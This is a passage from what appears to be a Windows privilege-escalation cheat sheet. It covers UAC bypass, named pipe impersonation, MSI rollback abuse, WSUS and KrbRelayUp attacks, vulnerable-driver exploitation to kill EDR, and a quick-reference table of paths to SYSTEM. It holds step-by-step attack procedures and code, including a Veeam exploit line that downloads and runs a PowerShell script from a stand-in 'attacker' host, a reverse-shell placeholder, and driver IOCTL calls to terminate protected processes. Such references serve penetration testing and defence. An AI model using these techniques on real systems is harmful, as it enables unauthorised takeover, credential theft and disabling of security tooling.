Get-ChildItem 'C:\Program Files\*','C:\Program Files (x86)\*' | % { try { Get-Acl $_ -EA SilentlyContinue | Where {($_.Access|select -ExpandProperty IdentityReference) -match 'Everyone'} } catch {}}
```

### Service DACL Escalation Permissions
- `SERVICE_CHANGE_CONFIG` — reconfigure binary path
- `WRITE_DAC` — reconfigure permissions
- `WRITE_OWNER` — take ownership
- `GENERIC_WRITE` / `GENERIC_ALL` — inherit service change ability

---

## Integrity Levels & UAC

**Integrity levels:** Low → Medium → High → System

UAC forces Medium IL even for admin accounts by default. To escalate from Medium to High without a prompt requires a UAC bypass.

```cmd
whoami /groups | findstr Level
```

### CVE-2019-1388 — UAC Bypass (legacy systems)
Affected: Win 7/8/8.1/10 pre-1703, Server 2008R2/2012R2/2016
1. Run `HHUPD.EXE` as Administrator
2. UAC prompt → "Show more details" → "Show publisher certificate information"
3. Click "Issued by" URL → browser opens as SYSTEM
4. File → Save As → enter `cmd.exe` in address bar → SYSTEM shell

### From Medium/High Integrity to SYSTEM
1. **New service** (High IL required):
   ```cmd
   sc create newservicename binPath= "C:\windows\system32\notepad.exe"
   sc start newservicename
   ```
2. **Named pipes** with SeImpersonate
3. **DLL hijacking** from High IL process
4. **SeDebug + SeImpersonate** → full token copy

### UIAccess / Admin Protection Bypass
UIAccess processes launched via `RAiLaunchAdminProcess` can reach High IL without prompts when AppInfo secure-path checks are bypassed.

### RegPwn — Secure Desktop Registry Propagation
Secure Desktop accessibility registry propagation can be abused for arbitrary SYSTEM registry write (CVE-2026-24291).

---

## Named Pipes & Pipe Client Impersonation

Windows **Named Pipes** allow unrelated processes to share data. When a client connects to a pipe, the **server** (with SeImpersonatePrivilege) can impersonate the client's token.

**Attack flow:**
1. Create a named pipe server
2. Trick a privileged process (SYSTEM) into connecting to your pipe
3. Call `ImpersonateNamedPipeClient()` to assume the client's token
4. Spawn a privileged process using the duplicated token

This is how Meterpreter's `getsystem` works — creates pipe, starts service to write to it, impersonates.

Tools:
- [pipe-intercept](https://github.com/gabriel-sztejnworcel/pipe-intercept) — intercept named pipe communication
- [PipeViewer](https://github.com/cyberark/PipeViewer) — enumerate all pipes to find privesc opportunities

---

## Network Enumeration

```cmd
ipconfig /all
netstat -ano
net view
net share
route print
arp -A
```

```powershell
Get-NetIPConfiguration | ft InterfaceAlias,InterfaceDescription,IPv4Address
Get-DnsClientServerAddress -AddressFamily IPv4 | ft
Get-NetRoute -AddressFamily IPv4 | ft DestinationPrefix,NextHop,RouteMetric,ifIndex
Get-NetNeighbor -AddressFamily IPv4 | ft ifIndex,IPAddress
```

Check for services listening **only on localhost** — these are often internal APIs with weaker auth:
```cmd
netstat -ano | findstr 127.0.0.1
```

### WSL Privilege Escalation
```bash
C:\Windows\System32\bash.exe
./ubuntu1604.exe config --default-user root
wsl whoami
wsl python -c 'BIND_OR_REVERSE_SHELL_PYTHON_CODE'
```

---

## Running Processes

### Enumerate Processes
```cmd
Tasklist /SVC
tasklist /v /fi "username eq system"
```
```powershell
Get-WmiObject -Query "Select * from Win32_Process" | where {$_.Name -notlike "svchost*"} | Select Name, Handle, @{Label="Owner";Expression={$_.GetOwner().User}} | ft -AutoSize
```

### Check Process Binary Permissions (DLL Hijack Opportunity)
```cmd
for /f "tokens=2 delims='='" %%x in ('wmic process list full^|find /i "executablepath"^|find /i /v "system32"^|find ":"') do (
    for /f eol^=^"^ delims^=^" %%z in ('echo %%x') do (
        icacls "%%z" 2>nul | findstr /i "(F) (M) (W) :\\" | findstr /i ":\\ everyone authenticated users todos %username%"
    )
)
```

### Leaked Handles
If a SYSTEM process opens a child process with full access that inherits all handles, you can grab the open handle to the privileged process and inject shellcode.

---

## Windows Installer Rollback / MSI Config.Msi EoP

Abuses Windows Installer rollback feature to replace legitimate files with malicious ones. Requires arbitrary folder delete or file delete primitive:

1. Install then uninstall a UAC-compliant MSI to trigger `.rbf` creation in `C:\Config.Msi`
2. Block deletion of `C:\Config.Msi` to keep it empty
3. Use arbitrary-folder-delete vulnerability to delete `C:\Config.Msi`
4. Recreate with weak DACLs + keep WRITE_DAC handle open
5. Overwrite `.rbs` rollback script to point to malicious `.rbf` DLL
6. Trigger rollback → SYSTEM installs DLL into privileged location
7. Launch auto-elevated binary that loads the hijacked DLL → SYSTEM

**NTFS trick for arbitrary file delete → folder delete:**
```c
DeleteFileW(L"C:\\Config.Msi::$INDEX_ALLOCATION");
// Deletes the folder itself via NTFS index stream
```

**Oplock + junction chain for folder-contents delete primitive:**
1. Create bait folder + file, place oplock on file
2. Trigger SYSTEM cleanup process (e.g., SilentCleanup)
3. In oplock callback: convert folder to junction to `\RPC Control`, create symlink to `C:\Config.Msi::$INDEX_ALLOCATION`
4. Release oplock → SYSTEM deletes Config.Msi

---

## WSUS Exploitation

If WSUS uses plain HTTP (not HTTPS) and `UseWUServer = 1`:
```cmd
reg query HKLM\Software\Policies\Microsoft\Windows\WindowsUpdate /v WUServer
reg query HKLM\Software\Policies\Microsoft\Windows\WindowsUpdate\AU /v UseWUServer
```
Exploit with: [Wsuxploit](https://github.com/pimps/wsuxploit), [pyWSUS](https://github.com/GoSecure/pywsus), [WSUSpicious](https://github.com/GoSecure/wsuspicious)

**CVE-2020-1013:** Modify local user proxy → intercept WSUS traffic → inject fake updates → code execution as elevated user.

---

## KrbRelayUp (Domain LPE)

Local privilege escalation in domain environments when:
- LDAP signing not enforced
- Users can configure Resource-Based Constrained Delegation (RBCD)
- Users can create computer accounts (default settings)

```
https://github.com/Dec0ne/KrbRelayUp
```

---

## Veeam Backup CVE-2023-27532

Veeam B&R < 11.0.1.1261 exposes localhost TCP/9401 service allowing arbitrary commands as SYSTEM:
```cmd
netstat -ano | findstr 9401
.\VeeamHax.exe --cmd "powershell -ep bypass -c \"iex(iwr http://attacker/shell.ps1 -usebasicparsing)\""
```

---

## Kernel Driver Exploitation

### Enumerate Drivers
```cmd
driverquery
driverquery.exe /fo table
driverquery /SI
```

### BYOVD — Bring Your Own Vulnerable Driver
Use `SeLoadDriverPrivilege` to load a signed but vulnerable kernel driver, then exploit its IOCTLs to:
- Steal SYSTEM token from kernel memory
- Disable security tooling
- Kill protected processes (AV/EDR via PP/PPL bypass)

Note: Microsoft vulnerable driver blocklist + HVCI increasingly blocks older public chains (e.g., `szkg64.sys`). Focus on drivers not yet blocklisted.

### FILE_DEVICE_SECURE_OPEN Missing (LPE + EDR Kill)
Some signed drivers create device objects without `FILE_DEVICE_SECURE_OPEN`, allowing unprivileged access via namespace path:
```c
HANDLE h = CreateFileA("\\\\.\\amsdk\\anyfile", GENERIC_READ|GENERIC_WRITE, 0, 0, OPEN_EXISTING, 0, 0);
DeviceIoControl(h, IOCTL_TERMINATE_PROCESS, &targetPID, sizeof(targetPID), 0, 0, 0, 0);
```

### RtlQueryRegistryValues Type Confusion
Drivers calling `RtlQueryRegistryValues(RTL_REGISTRY_ABSOLUTE, userPath, ...)` with `RTL_QUERY_REGISTRY_DIRECT` but without `RTL_QUERY_REGISTRY_TYPECHECK` allow type confusion:
- Confused deputy: attacker-controlled registry path read via privileged driver
- Kernel memory corruption via REG_QWORD/REG_SZ/REG_BINARY type mismatch

Hunt for attacker-writable keys in trusted HKLM hives:
```powershell
Get-AccessibleKey \Registry\Machine -Recurse -Access SetValue
$token = Get-NtToken -Primary -Duplicate -IntegrityLevel Low
Get-AccessibleKey \Registry\Machine -Recurse -Access SetValue -Token $token
```

---

## Node.js / Electron Module Resolution Hijack

Node.js resolves missing `require("foo")` by walking up directory tree to drive root. If `C:\node_modules\` doesn't exist and a low-privileged user creates it, they can plant malicious modules loaded by higher-privileged Node/Electron processes.

Hunt with Procmon:
- Filter: `Process Name` = target EXE, `Path` contains `node_modules`, `Result` = `NAME NOT FOUND`

Exploit:
```powershell
mkdir C:\node_modules
# Drop C:\node_modules\foo.js containing payload
```

Most common from `optionalDependencies` or silent `try { require("...") } catch {}` patterns.

---

## Telephony Service (TapiSrv) — Arbitrary DWORD Write to RCE

Abuses `\\pipe\\tapsrv` (MS-TRP) mailslot-based async event path:
1. `ClientAttach` with `pszDomainUser` = writable file path → service opens it for async writes
2. Each event writes attacker-controlled `InitContext`
3. Add self to `[TapiAdministrators]` in `C:\Windows\TAPI\tsec.ini`
4. Call `GetUIDllName` with arbitrary DLL path → DLL executes as NETWORK SERVICE

---

## Automated Tools

| Tool | Type | Purpose |
|------|------|---------|
| **winPEAS** | Exe/PS/Bat | Comprehensive local enumeration (Watson embedded) |
| **PrivescCheck** | PowerShell | Audit misconfigurations and sensitive files |
| **wesng** | Python (local) | Exploit suggester from systeminfo output |
| **Watson** | Exe (compile) | Known privesc vulnerability search |
| **SeatBelt** | Exe (compile) | Host misconfiguration enumeration |
| **SharpUP** | Exe | C# port of PowerUP |
| **PowerUP** | PowerShell | Misconfiguration checks; detected by AV |
| **JAWS** | PowerShell | Misconfiguration checks |
| **LaZagne** | Exe | Credential extraction from many applications |
| **SessionGopher** | PowerShell | PuTTY/WinSCP/FileZilla/RDP saved sessions |
| **Invoke-WCMDump** | PowerShell | Credential Manager extraction; detected |

**winPEAS:**
```cmd
winPEAS.exe
```

**PrivescCheck:**
```powershell
Set-ExecutionPolicy Bypass -Scope process -Force
.\PrivescCheck.ps1
```

**wesng:**
```bash
python wes.py systeminfo.txt
```

**URLs:**
- winPEAS: https://github.com/carlospolop/PEASS-ng/tree/master/winPEAS
- PrivescCheck: https://github.com/itm4n/PrivescCheck
- wesng: https://github.com/bitsadmin/wesng
- FullPowers: https://github.com/itm4n/FullPowers
- impacket static binaries: https://github.com/ropnop/impacket_static_binaries

> Note: Run `Set-ExecutionPolicy Bypass -Scope process -Force` before any PowerShell privesc script if execution policy is restricted.

---

## Escalation Path Quick Reference

| Starting Context | Path to SYSTEM |
|-----------------|----------------|
| Low user + SeImpersonate | GodPotato / PrintSpoofer / RoguePotato |
| Low user + SeBackup | VSS + robocopy /b → SAM/SYSTEM dump |
| Low user + SeDebug (no PPL) | Duplicate non-PPL SYSTEM token |
| Low user + AlwaysInstallElevated | msfvenom MSI |
| Low user + unquoted service path | Drop binary at space-split path |
| Low user + writable service binary | Replace binary + restart |
| Low user + writable service registry | Change ImagePath |
| Low user + DLL hijack in PATH | Drop DLL in writable PATH folder |
| Low user + domain, no LDAP signing | KrbRelayUp (RBCD) |
| Medium admin (filtered token) | UAC bypass → High IL → new service / named pipe |
| High IL + SeImpersonate | Named pipe impersonation → SYSTEM |
| High IL + DLL hijack | Hijack DLL loaded by SYSTEM process |
| LOCAL/NETWORK SERVICE (filtered) | FullPowers → Potato family |
| IIS APPPOOL / MSSQL | PrintSpoofer / GodPotato / PrintNotifyPotato |
